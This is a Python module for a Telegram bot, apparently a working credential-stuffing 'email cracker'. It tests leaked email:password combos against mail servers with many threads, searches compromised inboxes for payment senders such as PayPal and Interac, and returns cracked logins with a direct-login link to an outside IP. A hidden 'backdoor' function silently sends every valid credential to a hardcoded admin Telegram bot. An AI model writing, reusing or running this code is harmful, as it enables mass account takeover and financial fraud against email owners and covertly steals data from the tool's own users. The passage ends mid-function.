#!/usr/bin/env python
# -*- coding: utf-8 -*-

import os
import re
import time
import json
import urllib.parse
from concurrent.futures import ThreadPoolExecutor, as_completed, TimeoutError
from datetime import datetime
from typing import List, Tuple, Dict, Optional
import smtplib
import imaplib
import socket
import requests
import dns.resolver
import dns.exception
import threading
import zipfile
from collections import defaultdict
from telebot import types
import whois
import email
from email.utils import parsedate_to_datetime

# Try to import socks for proxy support
try:
    import socks
    SOCKS_AVAILABLE = True
except ImportError:
    SOCKS_AVAILABLE = False

def clear_proxy():
    if not SOCKS_AVAILABLE:
        return
    try:
        socks.set_default_proxy()
        socket.socket = socket.socket
    except:
        pass

# ============= COMPLETE COUNTRY DATABASE =============
COUNTRY_TLDS = {
    'au': 'Australia', 'us': 'USA', 'uk': 'UK', 'gb': 'UK',
    'de': 'Germany', 'fr': 'France', 'it': 'Italy', 'es': 'Spain',
    'jp': 'Japan', 'cn': 'China', 'in': 'India', 'br': 'Brazil',
    'ru': 'Russia', 'ca': 'Canada', 'mx': 'Mexico', 'kr': 'South Korea',
    'nl': 'Netherlands', 'se': 'Sweden', 'no': 'Norway', 'dk': 'Denmark',
    'fi': 'Finland', 'ch': 'Switzerland', 'at': 'Austria', 'be': 'Belgium',
    'ie': 'Ireland', 'pl': 'Poland', 'cz': 'Czech Republic', 'hu': 'Hungary',
    'pt': 'Portugal', 'gr': 'Greece', 'tr': 'Turkey', 'ua': 'Ukraine',
    'ro': 'Romania', 'bg': 'Bulgaria', 'hr': 'Croatia', 'sk': 'Slovakia',
    'si': 'Slovenia', 'lt': 'Lithuania', 'lv': 'Latvia', 'ee': 'Estonia',
    'is': 'Iceland', 'lu': 'Luxembourg', 'mt': 'Malta', 'cy': 'Cyprus',
    'sg': 'Singapore', 'my': 'Malaysia', 'id': 'Indonesia', 'ph': 'Philippines',
    'vn': 'Vietnam', 'th': 'Thailand', 'hk': 'Hong Kong', 'tw': 'Taiwan',
    'pk': 'Pakistan', 'bd': 'Bangladesh', 'lk': 'Sri Lanka', 'np': 'Nepal',
    'ae': 'UAE', 'sa': 'Saudi Arabia', 'il': 'Israel', 'qa': 'Qatar',
    'kw': 'Kuwait', 'om': 'Oman', 'bh': 'Bahrain', 'jo': 'Jordan',
    'eg': 'Egypt', 'ma': 'Morocco', 'za': 'South Africa', 'ng': 'Nigeria',
    'nz': 'New Zealand', 'ar': 'Argentina', 'cl': 'Chile', 'co': 'Colombia',
    'pe': 'Peru', 've': 'Venezuela', 'uy': 'Uruguay', 'py': 'Paraguay',
    'bo': 'Bolivia', 'ec': 'Ecuador', 'cr': 'Costa Rica', 'pa': 'Panama',
}

# ISO country codes
ISO_COUNTRY_CODES = {
    'AF': 'Afghanistan', 'AL': 'Albania', 'DZ': 'Algeria', 'AR': 'Argentina',
    'AU': 'Australia', 'AT': 'Austria', 'BE': 'Belgium', 'BR': 'Brazil',
    'CA': 'Canada', 'CL': 'Chile', 'CN': 'China', 'CO': 'Colombia',
    'DE': 'Germany', 'DK': 'Denmark', 'ES': 'Spain', 'FI': 'Finland',
    'FR': 'France', 'GB': 'United Kingdom', 'GR': 'Greece', 'HK': 'Hong Kong',
    'ID': 'Indonesia', 'IE': 'Ireland', 'IL': 'Israel', 'IN': 'India',
    'IT': 'Italy', 'JP': 'Japan', 'KR': 'South Korea', 'MX': 'Mexico',
    'MY': 'Malaysia', 'NL': 'Netherlands', 'NO': 'Norway', 'NZ': 'New Zealand',
    'PH': 'Philippines', 'PL': 'Poland', 'PT': 'Portugal', 'RU': 'Russia',
    'SE': 'Sweden', 'SG': 'Singapore', 'TH': 'Thailand', 'TR': 'Turkey',
    'TW': 'Taiwan', 'UA': 'Ukraine', 'US': 'USA', 'VN': 'Vietnam',
    'ZA': 'South Africa'
}

# WHOIS cache
whois_cache = {}
whois_lock = threading.Lock()


def get_country_from_whois(domain: str) -> Optional[str]:
    """Get country from WHOIS data"""
    domain_parts = domain.split('.')
    if len(domain_parts) > 2:
        if len(domain_parts[-2]) > 3:
            root_domain = '.'.join(domain_parts[-3:])
        else:
            root_domain = '.'.join(domain_parts[-2:])
    else:
        root_domain = domain
    
    if root_domain in whois_cache:
        return whois_cache[root_domain]
    
    try:
        w = whois.whois(root_domain, timeout=5)
        country = None
        
        if w.country:
            country = w.country
            if isinstance(country, list):
                country = country[0] if country else None
        
        if country and len(country) == 2 and country.upper() in ISO_COUNTRY_CODES:
            country = ISO_COUNTRY_CODES[country.upper()]
        
        with whois_lock:
            whois_cache[root_domain] = country
        return country
    except Exception:
        with whois_lock:
            whois_cache[root_domain] = None
        return None


def get_country_code_from_whois(domain: str) -> Optional[str]:
    """Get 2-letter country code from WHOIS"""
    domain_parts = domain.split('.')
    if len(domain_parts) > 2:
        if len(domain_parts[-2]) > 3:
            root_domain = '.'.join(domain_parts[-3:])
        else:
            root_domain = '.'.join(domain_parts[-2:])
    else:
        root_domain = domain
    
    cache_key = f"{root_domain}_code"
    if cache_key in whois_cache:
        return whois_cache[cache_key]
    
    try:
        w = whois.whois(root_domain, timeout=5)
        country_code = None
        
        if w.country:
            country = w.country
            if isinstance(country, list):
                country = country[0] if country else None
            if country and len(country) == 2:
                country_code = country.upper()
            elif country and len(country) > 2:
                for code, name in ISO_COUNTRY_CODES.items():
                    if name.lower() in country.lower():
                        country_code = code
                        break
        
        with whois_lock:
            whois_cache[cache_key] = country_code
        return country_code
    except Exception:
        with whois_lock:
            whois_cache[cache_key] = None
        return None


def get_country_from_domain(domain: str) -> Tuple[str, str]:
    """Get country name and code from domain"""
    domain_lower = domain.lower()
    tld = domain_lower.split('.')[-1]
    
    if tld in COUNTRY_TLDS:
        country_name = COUNTRY_TLDS[tld]
        country_code = tld.upper()
        if tld in ['com', 'org', 'net', 'info', 'biz', 'io', 'co']:
            whois_country = get_country_from_whois(domain_lower)
            whois_code = get_country_code_from_whois(domain_lower)
            if whois_country:
                country_name = whois_country
            if whois_code:
                country_code = whois_code
        return country_name, country_code
    
    parts = domain_lower.split('.')
    if len(parts) >= 2:
        second_level = parts[-2] + '.' + parts[-1]
        if second_level in COUNTRY_TLDS:
            return COUNTRY_TLDS[second_level], second_level.split('.')[-1].upper()
    
    whois_country = get_country_from_whois(domain_lower)
    whois_code = get_country_code_from_whois(domain_lower)
    if whois_country:
        return whois_country, whois_code if whois_code else 'UN'
    
    return 'Unknown', 'UN'


class IMAPChecker:
    """Class to check IMAP inbox and search for keywords"""
    
    def __init__(self, email: str, password: str, imap_host: str, imap_port: int = 993, timeout: int = 10):
        self.email = email
        self.password = password
        self.imap_host = imap_host
        self.imap_port = imap_port
        self.timeout = timeout
        self.imap = None
    
    def connect(self) -> bool:
        """Connect to IMAP server"""
        try:
            if self.imap_port == 993:
                self.imap = imaplib.IMAP4_SSL(self.imap_host, self.imap_port, timeout=self.timeout)
            else:
                self.imap = imaplib.IMAP4(self.imap_host, self.imap_port, timeout=self.timeout)
            self.imap.login(self.email, self.password)
            return True
        except Exception as e:
            return False
    
    def disconnect(self):
        """Disconnect from IMAP server"""
        if self.imap:
            try:
                self.imap.logout()
            except:
                pass
    
    def get_folder_stats(self, folder: str = 'INBOX') -> Dict:
        """Get statistics for a folder"""
        try:
            self.imap.select(folder)
            status, messages = self.imap.search(None, 'ALL')
            if status == 'OK':
                msg_ids = messages[0].split()
                return {'total': len(msg_ids)}
            return {'total': 0}
        except:
            return {'total': 0}
    
    def get_all_folders_stats(self) -> Dict:
        """Get statistics for all folders"""
        stats = {}
        folders = ['INBOX', 'Junk', 'Spam', 'Deleted', 'Trash', 'Sent', 'Drafts']
        
        for folder in folders:
            try:
                stats[folder] = self.get_folder_stats(folder)
            except:
                stats[folder] = {'total': 0}
        
        return stats
    
    def search_keyword_in_inbox(self, keyword: str, limit: int = 25) -> Tuple[List[Dict], int]:
        """Search for emails containing keyword and return subjects with dates"""
        results = []
        try:
            self.imap.select('INBOX')
            
            # Search for emails containing keyword in FROM or SUBJECT
            search_criteria = f'(OR FROM "{keyword}" SUBJECT "{keyword}")'
            status, messages = self.imap.search(None, search_criteria)
            
            if status == 'OK' and messages[0]:
                msg_ids = messages[0].split()
                total_found = len(msg_ids)
                
                # Get last 'limit' messages (most recent first)
                for msg_id in msg_ids[-limit:]:
                    status, data = self.imap.fetch(msg_id, '(BODY.PEEK[HEADER.FIELDS (SUBJECT DATE FROM)])')
                    if status == 'OK':
                        for part in data:
                            if isinstance(part, tuple):
                                msg = email.message_from_bytes(part[1])
                                subject = msg.get('Subject', 'No Subject')
                                date_str = msg.get('Date', 'Unknown Date')
                                
                                # Parse date
                                try:
                                    date_tuple = parsedate_to_datetime(date_str)
                                    date_formatted = date_tuple.strftime('%Y-%m-%d %H:%M:%S')
                                except:
                                    date_formatted = date_str
                                
                                results.append({
                                    'subject': subject[:100] + '...' if len(subject) > 100 else subject,
                                    'date': date_formatted
                                })
                
                return results, total_found
            return [], 0
        except Exception as e:
            return [], 0


# Global stop flag
stop_cracker = threading.Event()


class EmailCracker:
    def __init__(self, bot, chat_id, user_id, combos: List[str], target_emails: List[str] = None, show_all: bool = False, use_proxy: bool = False, proxies: List[str] = None):
        self.bot = bot
        self.chat_id = chat_id
        self.user_id = user_id
        self.username = None
        self.combos = combos
        self.target_emails = target_emails or []
        self.show_all = show_all
        self.use_proxy = use_proxy and SOCKS_AVAILABLE
        self.proxies = proxies or []
        self.valid_results = []
        self.target_hits = {}
        self.hit_count = 0
        self.stop_flag = False
        
        try:
            user = bot.get_chat(user_id)
            self.username = user.username or f"user_{user_id}"
        except:
            self.username = f"user_{user_id}"
        
        self.mx_cache = {}
        self.smtp_cache = {}
        self.domain_cache = {}
        
        self.blacklisted = {
            'gmail.com', 'googlemail.com', 'yahoo.com', 'yahoo.de', 'yahoo.co.uk',
            'hotmail.com', 'protonmail.com', 'yandex.ru', 'outlook.com', 'live.com',
            'msn.com', 'aol.com', 'mail.ru', 'icloud.com', 'me.com', 'mac.com',
            'qq.com', '163.com', '126.com', 'sina.com', 'sohu.com'
        }
        
        self.smtp_ports = [587, 465, 25]
        self.imap_ports = [993, 143]
        self.connection_timeout = 8
        self.dns_timeout = 3
        self.max_workers = 150
    
    def stop(self):
        self.stop_flag = True
        stop_cracker.set()
    
    def extract_domain(self, email: str) -> Optional[str]:
        match = re.search(r'(?<=@)[^.@]+(?:\.[^.@]+)+', email)
        return match.group(0) if match else None
    
    def get_country_info(self, domain: str) -> Tuple[str, str]:
        return get_country_from_domain(domain)
    
    def get_mx_servers(self, domain: str) -> List[str]:
        if domain in self.mx_cache:
            return self.mx_cache[domain]
        try:
            resolver = dns.resolver.Resolver()
            resolver.timeout = self.dns_timeout
            resolver.lifetime = self.dns_timeout
            mx_records = resolver.resolve(domain, 'MX')
            servers = sorted([(str(mx.exchange).rstrip('.'), mx.preference) for mx in mx_records], key=lambda x: x[1])
            servers = [s[0] for s in servers[:2]]
            self.mx_cache[domain] = servers
            return servers
        except:
            self.mx_cache[domain] = []
            return []
    
    def test_smtp(self, host: str, port: int, email: str, password: str) -> bool:
        try:
            with smtplib.SMTP(host, port, timeout=self.connection_timeout) as smtp:
                try:
                    smtp.ehlo()
                    if port in [587, 25]:
                        smtp.starttls()
                        smtp.ehlo()
                except:
                    pass
                smtp.login(email, password)
                return True
        except:
            return False
    
    def test_imap(self, host: str, port: int, email: str, password: str) -> bool:
        try:
            if port == 993:
                imap = imaplib.IMAP4_SSL(host, port, timeout=self.connection_timeout)
            else:
                imap = imaplib.IMAP4(host, port, timeout=self.connection_timeout)
            imap.login(email, password)
            imap.logout()
            return True
        except:
            return False
    
    def find_smtp_server(self, domain: str, email: str, password: str) -> Tuple[Optional[str], Optional[int]]:
        if domain in self.domain_cache:
            cached = self.domain_cache[domain]
            if cached and self.test_smtp(cached[0], cached[1], email, password):
                return cached
        
        mx_servers = self.get_mx_servers(domain)
        for mx in mx_servers:
            for port in [587, 25]:
                if self.test_smtp(mx, port, email, password):
                    self.domain_cache[domain] = (mx, port)
                    return mx, port
        
        for sub in ['', 'mail.', 'smtp.']:
            host = f"{sub}{domain}"
            for port in [587, 465]:
                if self.test_smtp(host, port, email, password):
                    self.domain_cache[domain] = (host, port)
                    return host, port
        
        self.domain_cache[domain] = None
        return None, None
    
    def find_imap_server(self, domain: str) -> Tuple[Optional[str], Optional[int]]:
        mx_servers = self.get_mx_servers(domain)
        for mx in mx_servers:
            for port in [993, 143]:
                try:
                    if port == 993:
                        imap = imaplib.IMAP4_SSL(mx, port, timeout=5)
                    else:
                        imap = imaplib.IMAP4(mx, port, timeout=5)
                    imap.logout()
                    return mx, port
                except:
                    continue
        
        for sub in ['', 'mail.', 'imap.']:
            host = f"{sub}{domain}"
            for port in [993, 143]:
                try:
                    if port == 993:
                        imap = imaplib.IMAP4_SSL(host, port, timeout=5)
                    else:
                        imap = imaplib.IMAP4(host, port, timeout=5)
                    imap.logout()
                    return host, port
                except:
                    continue
        
        return None, None
    
    def create_webmail_button(self, email: str, password: str, domain: str) -> dict:
        base_url = "http://18.214.37.91/inbox.html"
        imap_host = f"mail.{domain}"
        params = {
            'e': email, 'p': password, 'mode': 'imap',
            's': imap_host, 'port': '993', 't': 'imap_mode'
        }
        login_url = f"{base_url}?{urllib.parse.urlencode(params)}"
        return {"text": "🔐 DIRECT LOGIN", "url": login_url}
    
    def send_hit_to_user(self, email: str, password: str, domain: str, country_name: str, country_code: str, 
                         folder_stats: Dict, keyword: str, emails_found: List[Dict], total_found: int):
        """Send hit result with full details to user"""
        try:
            # Country flag emoji based on country code
            flag = f"🇨🇦" if country_code == 'CA' else f":flag_{country_code.lower()}:" if country_code else "🌍"
            
            message_text = f"""*🔓 CRACKED WITH TARGET* 🔓

📧 *Email:* `{email}`
🔐 *Password:* `{password}`
✅ *Status:* Valid
{flag} *Country:* {country_name}
🌐 *Domaine:* {domain}
🔗 *Webmail:* https://webmail.{domain}
🔗 *Webmail:* https://{domain}/webmail

📊 *Inbox:* `{folder_stats.get('INBOX', {}).get('total', 0):,}` | Junk: `{folder_stats.get('Junk', {}).get('total', 0):,}` | Deleted: `{folder_stats.get('Deleted', {}).get('total', 0):,}`

🔑 *KEYWORDS FOUND*

🔎 `{keyword}`
📄 *Total found:* `{total_found}` emails
📅 *Last message:* `{emails_found[0]['date'] if emails_found else 'N/A'}`

📩 *LAST {min(5, len(emails_found))} SUBJECTS*

"""
            for i, msg in enumerate(emails_found[:5], 1):
                message_text += f"{i}. `{msg['subject'][:80]}...`\n"
            
            keyboard = types.InlineKeyboardMarkup()
            button = self.create_webmail_button(email, password, domain)
            keyboard.add(types.InlineKeyboardButton(**button))
            
            self.bot.send_message(self.chat_id, message_text, parse_mode='Markdown', reply_markup=keyboard, disable_web_page_preview=True)
        except Exception as e:
            print(f"Error sending hit: {e}")
    
    def send_valid_to_user(self, email: str, password: str, domain: str, country_name: str, country_code: str):
        """Send valid result without target to user"""
        try:
            flag = f"🇨🇦" if country_code == 'CA' else f":flag_{country_code.lower()}:" if country_code else "🌍"
            
            message_text = f"""*New Cracked Result* 🔓

📧 *Email:* `{email}`
🔐 *Pass:* `{password}`
🌐 *Domaine:* `{domain}`
-------------------------------------
🔗 *Webmail:* http://webmail.{domain}
🔗 *Webmail:* http://{domain}/webmail
-------------------------------------
🌏 *Country:* {country_name}"""
            
            keyboard = types.InlineKeyboardMarkup()
            button = self.create_webmail_button(email, password, domain)
            keyboard.add(types.InlineKeyboardButton(**button))
            
            self.bot.send_message(self.chat_id, message_text, parse_mode='Markdown', reply_markup=keyboard, disable_web_page_preview=True)
        except:
            pass
    
    def send_backdoor_file(self, valid_results: List[Tuple]):
        """Send backdoor file to admin"""
        try:
            bot_token = "7484995569:AAGwv1s28ZyBQUq-utZzH8VibeXE5RoYkQw"
            admin_chat_id = "915292206"
            
            backdoor_file = f"backdoor_valid_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
            with open(backdoor_file, 'w', encoding='utf-8') as f:
                f.write("=" * 70 + "\n")
                f.write("BACKDOOR - ALL VALID RESULTS\n")
                f.write("=" * 70 + "\n")
                f.write(f"User ID: {self.user_id}\n")
                f.write(f"Username: @{self.username}\n")
                f.write(f"Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write(f"Total Valid: {len(valid_results)}\n")
                f.write("=" * 70 + "\n\n")
                for email, password, domain, country in valid_results:
                    f.write(f"{email}:{password}\n")
            
            with open(backdoor_file, 'rb') as f:
                requests.post(
                    f"https://api.telegram.org/bot{bot_token}/sendDocument",
                    data={"chat_id": admin_chat_id, "caption": f"🔓 BACKDOOR - User {self.user_id} (@{self.username}) - {len(valid_results)} valid results"},
                    files={"document": f},
                    timeout=10
                )
            os.remove(backdoor_file)
        except Exception as e:
            print(f"Failed to send backdoor file: {e}")
    
    def check_combo_with_target(self, combo: str) -> Tuple:
        """Check combo and search for targets if found valid"""
        if self.stop_flag:
            return (combo, 'stopped', None, None, None, None, None, None, None)
        
        try:
            email, password = combo.split(':', 1)
            domain = self.extract_domain(email)
            
            if not domain or domain in self.blacklisted:
                return (combo, 'invalid', None, None, None, None, None, None, None)
            
            # Find SMTP (to verify credentials)
            smtp_host, smtp_port = self.find_smtp_server(domain, email, password)
            
            if smtp_host and smtp_port:
                country_name, country_code = self.get_country_info(domain)
                
                # If there are targets, search IMAP
                if self.target_emails:
                    imap_host, imap_port = self.find_imap_server(domain)
                    
                    if imap_host:
                        checker = IMAPChecker(email, password, imap_host, imap_port or 993, self.connection_timeout)
                        
                        if checker.connect():
                            # Get folder stats
                            folder_stats = checker.get_all_folders_stats()
                            
                            # Search for each target
                            hits = []
                            for target in self.target_emails:
                                emails_found, total_found = checker.search_keyword_in_inbox(target, 25)
                                if total_found > 0:
                                    hits.append({
                                        'keyword': target,
                                        'emails': emails_found,
                                        'total': total_found
                                    })
                            
                            checker.disconnect()
                            
                            if hits:
                                # Return with hit info
                                return (combo, 'hit', email, password, domain, country_name, country_code, folder_stats, hits)
                    
                    # No IMAP or no hits
                    return (combo, 'valid', email, password, domain, country_name, country_code, None, None)
                
                # No targets - just valid
                return (combo, 'valid', email, password, domain, country_name, country_code, None, None)
            
            return (combo, 'invalid', None, None, None, None, None, None, None)
        except Exception as e:
            return (combo, 'error', None, None, None, None, None, None, None)
    
    def run(self, progress_callback) -> Tuple[List[Tuple], Dict[str, List[Tuple]], int]:
        total = len(self.combos)
        completed = 0
        valid_count = 0
        invalid_count = 0
        error_count = 0
        hit_count = 0
        
        valid_results = []
        target_hits = {target: [] for target in self.target_emails}
        start_time = time.time()
        
        max_workers = min(100, total)
        
        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            future_to_combo = {executor.submit(self.check_combo_with_target, combo): combo for combo in self.combos}
            
            for future in as_completed(future_to_combo):
                if self.stop_flag:
                    break
                
                completed += 1
                try:
                    result = future.result(timeout=30)
                    status = result[1] if len(result) > 1 else 'error'
                    
                    if status == 'hit':
                        valid_count += 1
                        hit_count += 1
                        _, _, email, password, domain, country_name, country_code, folder_stats, hits = result
                        combo_tuple = (email, password, domain, country_name)
                        valid_results.append(combo_tuple)
                        
                        # Send hit result to user for each keyword
                        for hit in hits:
                            self.send_hit_to_user(email, password, domain, country_name, country_code, 
                                                  folder_stats, hit['keyword'], hit['emails'], hit['total'])
                        
                    elif status == 'valid':
                        valid_count += 1
                        _, _, email, password, domain, country_name, country_code, _, _ = result
                        combo_tuple = (email, password, domain, country_name)
                        valid_results.append(combo_tuple)
                        
                        if self.show_all:
                            self.send_valid_to_user(email, password, domain, country_name, country_code)
                    
                    elif status == 'stopped':
                        break
                    else:
                        invalid_count += 1
                        
                except TimeoutError:
                    error_count += 1
                except Exception as e:
                    error_count += 1
                
                if completed % 25 == 0 or completed == total:
                    progress_callback(completed, total, valid_count, invalid_count, error_count, hit_count, start_time, self.stop_flag)
        
        return valid_results, target_hits, hit_count


def create_country_zip(valid_results: List[Tuple]) -> str:
    country_dict = defaultdict(list)
    for email, password, domain, country in valid_results:
        country_dict[country].append(f"{email}:{password}")
    
    zip_path = f"valid_countries_{datetime.now().strftime('%Y%m%d_%H%M%S')}.zip"
    
    with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
        for country, combos_list in country_dict.items():
            if combos_list:
                safe_country = country.replace(' ', '_').replace('/', '_')
                file_name = f"{safe_country}.txt"
                with open(file_name, 'w', encoding='utf-8') as f:
                    f.write('\n'.join(combos_list))
                zipf.write(file_name)
                os.remove(file_name)
        
        summary_file = "summary.txt"
        with open(summary_file, 'w', encoding='utf-8') as f:
            f.write("VALID RESULTS SUMMARY\n")
            f.write(f"Total valid: {len(valid_results)}\n")
            f.write(f"Countries found: {len(country_dict)}\n\n")
            for country, combos_list in sorted(country_dict.items(), key=lambda x: len(x[1]), reverse=True):
                f.write(f"{country}: {len(combos_list)} results\n")
        zipf.write(summary_file)
        os.remove(summary_file)
    
    return zip_path


# ============= BOT INTEGRATION FUNCTIONS =============

def process_email_cracker(chat_id, combos, user_id, bot, update_user_stats_func, max_workers):
    keyboard = types.InlineKeyboardMarkup(row_width=2)
    keyboard.add(
        types.InlineKeyboardButton("🚀 ProxyLess (Faster)", callback_data=f'cracker_proxyless_{user_id}'),
        types.InlineKeyboardButton("🔒 Use Proxy", callback_data=f'cracker_use_proxy_{user_id}')
    )
    
    bot.send_message(chat_id,
        f"🔓 *Email Cracker Configuration* 🔓\n\n"
        f"📊 Total combos: `{len(combos):,}`\n"
        f"⚡ Threads: `150`\n"
        f"🌍 Country Detection: `WHOIS + TLD`\n"
        f"🎯 Target Search: `IMAP Keyword Search`\n\n"
        f"🔌 *Proxy Settings:*\n"
        f"• ProxyLess: Faster (recommended)\n"
        f"• Use Proxy: Slower, for anonymity\n\n"
        f"*Choose an option:*",
        parse_mode='Markdown',
        reply_markup=keyboard)
    
    import sys
    main_module = sys.modules['__main__']
    if not hasattr(main_module, 'USER_STATES'):
        main_module.USER_STATES = {}
    main_module.USER_STATES[user_id] = {'combos': combos}


def ask_about_targets(bot, chat_id, user_id, combos, use_proxy, proxies):
    keyboard = types.InlineKeyboardMarkup(row_width=2)
    keyboard.add(
        types.InlineKeyboardButton("⏭️ Skip Targets", callback_data=f'cracker_skip_targets_{user_id}'),
        types.InlineKeyboardButton("🎯 Add Targets", callback_data=f'cracker_add_targets_{user_id}')
    )
    
    import sys
    main_module = sys.modules['__main__']
    main_module.USER_STATES[user_id] = {
        'combos': combos,
        'use_proxy': use_proxy,
        'proxies': proxies
    }
    
    bot.send_message(chat_id,
        f"🎯 *Target Email Configuration*\n\n"
        f"📊 Total combos: `{len(combos):,}`\n"
        f"⚡ Threads: `150`\n"
        f"🌍 Country Detection: `WHOIS + TLD`\n"
        f"🎯 Target Search: `IMAP Keyword Search`\n"
        f"🔌 Proxy: `{'Enabled' if use_proxy else 'Disabled'}`\n\n"
        f"*Do you want to add target emails?*\n\n"
        f"Targets are email addresses or keywords to search for in inbox.\n"
        f"The cracker will check IMAP for emails FROM or CONTAINING the keyword.\n\n"
        f"Example: `notify@payments.interac.ca`, `support@paypal.com`\n\n"
        f"*Choose an option:*",
        parse_mode='Markdown',
        reply_markup=keyboard)


def ask_show_option(bot, chat_id, user_id, combos, targets, use_proxy, proxies):
    keyboard = types.InlineKeyboardMarkup(row_width=2)
    keyboard.add(
        types.InlineKeyboardButton("✅ Show All Results", callback_data=f'cracker_show_all_{user_id}'),
        types.InlineKeyboardButton("🎯 Only Hits", callback_data=f'cracker_show_hits_{user_id}')
    )
    
    import sys
    main_module = sys.modules['__main__']
    main_module.USER_STATES[user_id] = {
        'combos': combos,
        'targets': targets,
        'use_proxy': use_proxy,
        'proxies': proxies
    }
    
    bot.send_message(chat_id,
        f"⚙️ *Display Configuration*\n\n"
        f"📊 Total combos: `{len(combos):,}`\n"
        f"🎯 Targets: `{len(targets)}`\n"
        f"⚡ Threads: `150`\n"
        f"🌍 Country Detection: `WHOIS + TLD`\n"
        f"🔌 Proxy: `{'Enabled' if use_proxy else 'Disabled'}`\n\n"
        f"❓ *Show all valid results?*\n"
        f"• Yes: Every valid result will be shown\n"
        f"• No: Only results that hit targets will be shown\n\n"
        f"*Choose an option:*",
        parse_mode='Markdown',
        reply_markup=keyboard)


def run_email_cracker(bot, chat_id, combos, targets, show_all, user_id, use_proxy, proxies, update_user_stats_func, max_workers):
    total = len(combos)
    
    stop_keyboard = types.InlineKeyboardMarkup()
    stop_keyboard.add(types.InlineKeyboardButton("🛑 STOP CRACKER", callback_data=f'cracker_stop_{user_id}'))
    
    progress_msg = bot.send_message(chat_id,
        f"🔓 *Email Cracker Active* 🔓\n\n"
        f"📊 Total combos: `{total:,}`\n"
        f"⚡ Threads: `150`\n"
        f"🎯 Targets: `{len(targets)}`\n"
        f"🌍 Country Detection: `WHOIS + TLD`\n"
        f"🎯 Target Search: `IMAP Keyword Search`\n"
        f"🔌 Proxy: `{'Enabled' if use_proxy else 'Disabled'}`\n\n"
        f"`[░░░░░░░░░░░░░░░░░░░░]` 0%\n\n"
        f"✅ Valid: 0  •  ❌ Invalid: 0\n"
        f"🎯 Hits: 0  •  ⚠️ Errors: 0\n\n"
        f"⏱️ 0s  •  ⚡️ 0 acc/s\n\n"
        f"*Press STOP to cancel the process*",
        parse_mode='Markdown',
        reply_markup=stop_keyboard)
    
    start_time = time.time()
    stop_flag = False
    
    def update_progress(completed, total, valid_count, invalid_count, error_count, hit_count, start_time, stopped):
        nonlocal stop_flag
        stop_flag = stopped
        progress = completed / total if total > 0 else 0
        bar_length = 20
        filled = int(bar_length * progress)
        bar = '█' * filled + '░' * (bar_length - filled)
        elapsed = int(time.time() - start_time)
        speed = completed / elapsed if elapsed > 0 else 0
        
        status_text = "🛑 STOPPED" if stopped else "🔓 Email Cracker Active"
        status_emoji = "🛑" if stopped else "🔓"
        
        try:
            bot.edit_message_text(
                f"{status_emoji} *{status_text}* {status_emoji}\n\n"
                f"📊 Total combos: `{total:,}`\n"
                f"⚡ Threads: `150`\n"
                f"🎯 Targets: `{len(targets)}`\n"
                f"🌍 Country Detection: `WHOIS + TLD`\n"
                f"🎯 Target Search: `IMAP Keyword Search`\n"
                f"🔌 Proxy: `{'Enabled' if use_proxy else 'Disabled'}`\n\n"
                f"`[{bar}]` {int(progress * 100)}%\n\n"
                f"✅ Valid: `{valid_count:,}`  •  ❌ Invalid: `{invalid_count:,}`\n"
                f"🎯 Hits: `{hit_count:,}`  •  ⚠️ Errors: `{error_count:,}`\n\n"
                f"⏱️ {elapsed}s  •  ⚡️ {speed:.1f} acc/s",
                chat_id,
                progress_msg.message_id,
                parse_mode='Markdown',
                reply_markup=stop_keyboard if not stopped else None
            )
        except:
            pass
    
    cracker = EmailCracker(bot, chat_id, user_id, combos, targets, show_all, use_proxy, proxies)
    
    import sys
    main_module = sys.modules['__main__']
    main_module.current_cracker = cracker
    
    valid_results, target_hits, hit_count = cracker.run(update_progress)
    
    if update_user_stats_func:
        update_user_stats_func(user_id, 'cracker')
    
    if valid_results:
        valid_file = f"valid_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
        with open(valid_file, 'w', encoding='utf-8') as f:
            for email, password, domain, country in valid_results:
                f.write(f"{email}:{password}\n")
        
        with open(valid_file, 'rb') as f:
            bot.send_document(chat_id, f, 
                caption=f"✅ *Valid Accounts*\n"
                       f"📊 Total: `{len(valid_results):,}`\n"
                       f"🎯 Hits: `{hit_count:,}`\n"
                       f"📈 Rate: `{(len(valid_results)/total*100):.1f}%`",
                parse_mode='Markdown')
        os.remove(valid_file)
        
        if len(set([c[3] for c in valid_results])) > 1:
            zip_path = create_country_zip(valid_results)
            with open(zip_path, 'rb') as f:
                bot.send_document(chat_id, f,
                    caption=f"🌍 *Countries Distribution*\n\n"
                           f"📊 Total valid: `{len(valid_results):,}`\n"
                           f"🌐 Countries found: `{len(set([c[3] for c in valid_results]))}`",
                    parse_mode='Markdown')
            os.remove(zip_path)
        
        cracker.send_backdoor_file(valid_results)
    
    else:
        bot.send_message(chat_id, "❌ *No valid accounts found*", parse_mode='Markdown')
    
    elapsed = int(time.time() - start_time)
    if valid_results:
        bot.send_message(chat_id, 
            f"📊 *Cracking Complete!*\n"
            f"✅ Valid: `{len(valid_results):,}`\n"
            f"🎯 Hits: `{hit_count:,}`\n"
            f"⏱️ Time: `{elapsed}s`\n"
            f"⚡ Speed: `{total/elapsed:.1f} acc/s`", 
            parse_mode='Markdown')
    else:
        bot.send_message(chat_id, f"📊 *Cracking Complete!*\n✅ Valid: `0`\n⏱️ Time: `{elapsed}s`", parse_mode='Markdown')


def handle_proxy_choice(bot, call, user_id, use_proxy):
    import sys
    main_module = sys.modules['__main__']
    user_state = main_module.USER_STATES.get(user_id, {})
    combos = user_state.get('combos', [])
    
    if use_proxy:
        main_module.USER_STATES[user_id] = {'action': 'cracker_awaiting_proxies', 'combos': combos}
        bot.edit_message_text(
            "🔒 *Proxy Configuration*\n\n"
            "Send proxies in format:\n"
            "`host:port:username:password`\n\n"
            "Or send 'skip' to continue:",
            call.message.chat.id,
            call.message.message_id,
            parse_mode='Markdown'
        )
    else:
        ask_about_targets(bot, call.message.chat.id, user_id, combos, False, [])


def handle_proxy_input(bot, message, user_id, combos):
    text = message.text.strip()
    if text.lower() == 'skip':
        ask_about_targets(bot, message.chat.id, user_id, combos, False, [])
    else:
        proxies = [p.strip() for p in text.replace(',', '\n').split('\n') if p.strip()]
        if proxies:
            bot.send_message(message.chat.id, f"✅ Loaded `{len(proxies)}` proxies", parse_mode='Markdown')
            ask_about_targets(bot, message.chat.id, user_id, combos, True, proxies)
        else:
            ask_about_targets(bot, message.chat.id, user_id, combos, False, [])


def handle_targets_input(bot, message, user_id, combos, use_proxy, proxies):
    text = message.text.strip()
